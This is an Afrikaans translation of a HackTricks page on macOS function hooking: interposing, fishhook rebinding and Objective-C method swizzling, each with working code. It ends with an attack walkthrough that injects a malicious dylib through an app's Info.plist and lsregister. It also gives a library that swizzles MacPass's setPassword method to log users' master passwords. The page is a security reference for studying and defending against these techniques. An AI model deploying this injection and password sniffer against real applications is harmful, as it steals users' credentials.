# <span class="translation-source-anchor" id="macos-function-hooking"></span>macOS-funksiehaakwerk

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Funksie-interponering

Skep ’n **dylib** met ’n **`__interpose` (`__DATA___interpose`)** -afdeling (of ’n afdeling gemerk met **`S_INTERPOSING`**) wat tupels van **funksiewysers** bevat wat na die **oorspronklike** en die **vervangings** -funksies verwys.

Voeg dan die dylib **in** met **`DYLD_INSERT_LIBRARIES`** (die interponering moet plaasvind voordat die hoofprogram laai). Dit is vanselfsprekend dat die [**beperkings** wat op die gebruik van **`DYLD_INSERT_LIBRARIES`** van toepassing is, ook hier geld](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Interponeer printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Die **`DYLD_PRINT_INTERPOSING`** -omgewingsveranderlike kan gebruik word om interponering te ontfout en sal die interponeringsproses druk.

Let ook daarop dat **interponering tussen die proses en die gelaaide biblioteke plaasvind**; dit werk nie met die gedeelde biblioteekkas nie.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Dinamiese interponering

Dit is nou ook moontlik om ’n funksie dinamies te interponeer deur die funksie **`dyld_dynamic_interpose`** te gebruik. Dit maak dit moontlik om ’n funksie **programmaties** **tydens looptyd** te interposeer, in plaas daarvan om dit net van die **begin af** te doen.

Jy hoef net die **tupels** aan te dui van die **funksie wat vervang moet word en die vervangings** funksie.

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Herbinding van die invoertabel (fishhook-styl)

As jy reeds kode-uitvoering **binne die proses** het en ’n **ingevoerde C-funksie** wil haak sonder om die teiken weer te begin, is **simboolherbinding** ’n baie algemene primitief (gewild gemaak deur **`fishhook`**).

In plaas daarvan om die **`__interpose`** -afdeling te gebruik, deurkruis hierdie tegniek die Mach-O-metadata (`__LINKEDIT` -> indirekte simbooltabel -> `__la_symbol_ptr` / `__nl_symbol_ptr`) en **skryf die invoergleuf oor** wat deur die huidige beeld gebruik word. Dit is baie nuttig om funksies in ’n **reeds lopende** proses te haak, of om **net een beeld** met **`rebind_symbols_image`** te haak.<sup>[[2]](#references)</sup>

> [!TIP]
> Dit beïnvloed slegs oproepe wat werklik deur ’n **invoerwyser** gaan. As die teikenfunksie **direk binne dieselfde beeld aangeroep word**, is daar geen ingevoerde gleuf om oor te skryf nie, en daarom sal hierdie tegniek nie daardie oproeppunt opmerk nie.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

In onlangse macOS-weergawes is baie teikens vir herbinding nie meer in skryfbare **`__DATA`** -bladsye nie. Herbinders moet **`__DATA_CONST`** gewoonlik tydelik skryfbaar maak voordat hulle die wyser regmaak. Verder moet jy op Apple Silicon / **`arm64e`** geverifieerde wysers en ekstra indireksie in **`__AUTH_CONST.__auth_got`** verwag; ’n herbinder wat net die klassieke afdelings vir lui/nie-lui simboolwysers deursoek, kan dus sommige oproeppunte mis.<sup>[[3]](#references)</sup>

> [!CAUTION]
> Die **`arm64e`** -ABI gebruik **wyserverifikasie (PAC)** vir baie funksiewysers. Blinde wyserinskrywings wat vroeër op Intel gewerk het, kan ’n oproeppunt op Apple Silicon breek. Wanneer jy jou eie herbinder of inlyn-haak skryf, moet jy gereed wees om **`<ptrauth.h>`** -hulpfunksies soos **`ptrauth_sign_unauthenticated`** of **`ptrauth_auth_and_resign`** te gebruik en spesifiek op **`arm64e`** -teikens te toets.

Vir meer besonderhede oor **`__AUTH`**, **`__AUTH_CONST`** en **`__auth_got`**, kyk na [hierdie bladsy](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Metodeswizzling

In Objective-C word 'n metode soos volg aangeroep: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Die **objek**, die **metode** en die **parameters** is nodig. En wanneer 'n metode aangeroep word, word 'n **boodskap gestuur** met behulp van die funksie **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Die objek is **`someObject`**, die metode is **`@selector(method1p1:p2:)`** en die argumente is **value1**, **value2**.

Deur die objekstrukture te volg, is dit moontlik om 'n **skikking van metodes** te bereik waar die **name** en **aanwysers** na die metodekode **geleë** is.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Let daarop dat, omdat metodes en klasse op grond van hul name verkry word, hierdie inligting in die binêre lêer gestoor word. Dit is dus moontlik om dit met `otool -ov </path/bin>` of [`class-dump </path/bin>`](https://github.com/nygard/class-dump) op te spoor.

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Toegang tot die rou metodes

Dit is moontlik om toegang te kry tot metode-inligting, soos die naam, die aantal parameters of die adres, soos in die volgende voorbeeld:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Metodeswizzling met method_exchangeImplementations

Die funksie **`method_exchangeImplementations`** laat jou toe om die **adres** van die **implementering** van **implementering** van **die een funksie vir die ander**.

> [!CAUTION]
> Wanneer 'n funksie dus aangeroep word, is dit die **ander een wat uitgevoer word**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> In hierdie geval, as die **implementeringskode van die wettige** metode die **metode** se **naam** **nagaan** , kan dit hierdie swizzling **opspoor** en keer dat dit uitgevoer word.
>
> Die volgende tegniek het nie hierdie beperking nie.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Metodeswizzling met method_setImplementation

Die vorige formaat is vreemd, want jy verander die implementering van twee metodes met mekaar. Met die funksie **`method_setImplementation`** kan jy die **implementering** van 'n **metode met die ander een** **verander**.

Onthou net om die **adres van die oorspronklike implementering te stoor** as jy dit vanuit die nuwe implementering wil aanroep voordat jy dit oorskryf, want daarna sal dit baie moeiliker wees om daardie adres op te spoor.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Metodologie vir haakaanvalle

Op hierdie bladsy is verskillende maniere bespreek om funksies te haak. Dit het egter behels dat **kode binne die proses uitgevoer word om dit aan te val**.

Om dit te doen, is die maklikste tegniek om ’n [Dyld via omgewingsveranderlikes of kaping](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) in te spuit. Dit kan egter, dink ek, ook via [Dylib-prosesinspuiting](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port) gedoen word.

Albei opsies is egter **beperk** tot **onbeskermde** binaries/prosesse. Lees meer oor die beperkings van elke tegniek.

’n Funksie-onderskepaanval is egter baie spesifiek: ’n aanvaller sal dit doen om **sensitiewe inligting binne ’n proses te steel** (anders sou jy bloot ’n prosesinspuitingsaanval uitvoer). Hierdie sensitiewe inligting kan in toepassings wees wat deur gebruikers afgelaai is, soos MacPass.

Die aanvaller se benadering sou dus wees om óf ’n kwesbaarheid te vind óf die toepassing se handtekening te verwyder, die **`DYLD_INSERT_LIBRARIES`** -omgewingsveranderlike via die toepassing se Info.plist in te voeg en iets soos die volgende by te voeg:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

en dan die toepassing **weer te registreer** :

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Voeg die kode vir onderskepping by daardie biblioteek om die inligting te onttrek: wagwoorde, boodskappe...

> [!CAUTION]
> Let daarop dat macOS in nuwer weergawes **die handtekening verwyder** van die toepassing se binêre lêer en dit voorheen uitgevoer is, macOS die toepassing **nie meer sal uitvoer nie** .

#### <span class="translation-source-anchor" id="library-example"></span>Biblioteekvoorbeeld

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Metode-swizzling - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: ’n Biblioteek wat die proses vereenvoudig om simbole in Mach-O-binêre lêers dinamies te herkoppel](https://github.com/facebook/fishhook)
- [3] [Wyserverifikasie — Clang-dokumentasie](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


